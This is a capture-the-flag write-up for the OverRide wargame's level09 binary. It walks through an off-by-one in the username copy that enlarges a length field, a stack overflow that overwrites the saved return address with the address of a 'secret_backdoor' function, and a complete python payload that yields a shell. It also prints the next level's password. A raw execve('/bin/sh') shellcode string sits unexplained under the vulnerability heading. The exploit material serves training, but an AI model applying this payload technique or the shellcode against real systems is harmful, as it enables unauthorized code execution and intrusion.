# Program preview

after running the program we can see it give you a welcome message and ask you for your username and then ask you for your message.

```text
level09@OverRide:~$ ./level09 
--------------------------------------------
|   ~Welcome to l33t-m$n ~    v1337        |
--------------------------------------------
>: Enter your username
>>: akatfi
>: Welcome, akatfi
>: Msg @Unix-Dude
>>: hello world
>: Msg sent!
```
we can see that the program store our username and message into a memory and then print the welcome message with our username and then print the message sent.

we see here the memory is allocated for the username and message and then the program store our input into the memory.

```text
0x7fffffffe510  <-- msg starts
|
| hello world
|
0x7fffffffe59c  <-- username should start
|
| akatfi
|
0x7fffffffe5c4  <-- len
|
| 140
|
0x7fffffffe5d0  <-- saved RBP
|
0x7fffffffe5d8  <-- saved RIP
```
# the vulnerability
\x31\xf6\x31\xd2\x52\x48\xbf\x2f\x2f\x62\x69\x6e\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58\x0f\x05


we have buffer overflow in the msg input, it depends on the length we have,and we can chnage this length using the len variable, and we can change the len using the username input cause the len have a buffer size of 40 bytes and in the function `set_username` we have a loop that copy from the username addresses until find 40 bytes or null bytes.

```text
               username                 len
               40 bytes               4 bytes

0x8c                                     0xb4
 |                                         |
 v                                         v

+----+----+----+----+----+----+----+----+----+
| A  | B  | .. | C  | L0 | L1 | L2 | L3 |
+----+----+----+----+----+----+----+----+
                         ^
                         |
                 username[40]
```

the username input give as the ability to change in len variable and then we can use this len variable to change the length of the msg input and then we can overflow the msg buffer and overwrite the saved RIP and then we can control the execution flow of the program cause the username holds 40 bytes but the loop copy 41 bytes.

now we can overwrite the saved RIP, we have a function in the code segment called `secret_backdoor` that call a `fget` after it give the buffer to system call, so we can use this function to get a shell.

get the address of it :

```text
(gdb) run
Starting program: /home/users/level09/level09 
warning: no loadable sections found in added symbol-file system-supplied DSO at 0x7ffff7ffa000

Breakpoint 1, 0x0000555555554aac in main ()
(gdb) p secret_backdoor 
$2 = {<text variable, no debug info>} 0x55555555488c <secret_backdoor>
```

now we have the address of the functions and we get the offeset of the saved RIP from the start of the msg buffer `200 bytes`

# Final Payload


```shell
(python -c "print 40 * 'a' + '\xd4' + '\n' + 'a' * 200 + '\x8c\x48\x55\x55\x55\x55\x00\x00' + '/bin/sh'"; cat -) | ./level09 
--------------------------------------------
|   ~Welcome to l33t-m$n ~    v1337        |
--------------------------------------------
>: Enter your username
>>: >: Welcome, aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa�>: Msg @Unix-Dude
>>: >: Msg sent!
cat /home/users/end/.pass
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```

- `40 * 'a'` : fill the username buffer with 40 bytes of 'a'
- `'\xd4'` : overwrite the len variable with 0xd4 (212 in decimal) to allow for a larger message input
- `'\n'` : newline character
- `'a' * 200` : fill the msg buffer with 200 bytes of 'a'
- `'\x8c\x48\x55\x55\x55\x55\x00\x00'` : overwrite the saved RIP with the address of `secret_backdoor` function
- `'/bin/sh'` : the command to be executed by the `system` call in the `secret_backdoor` function

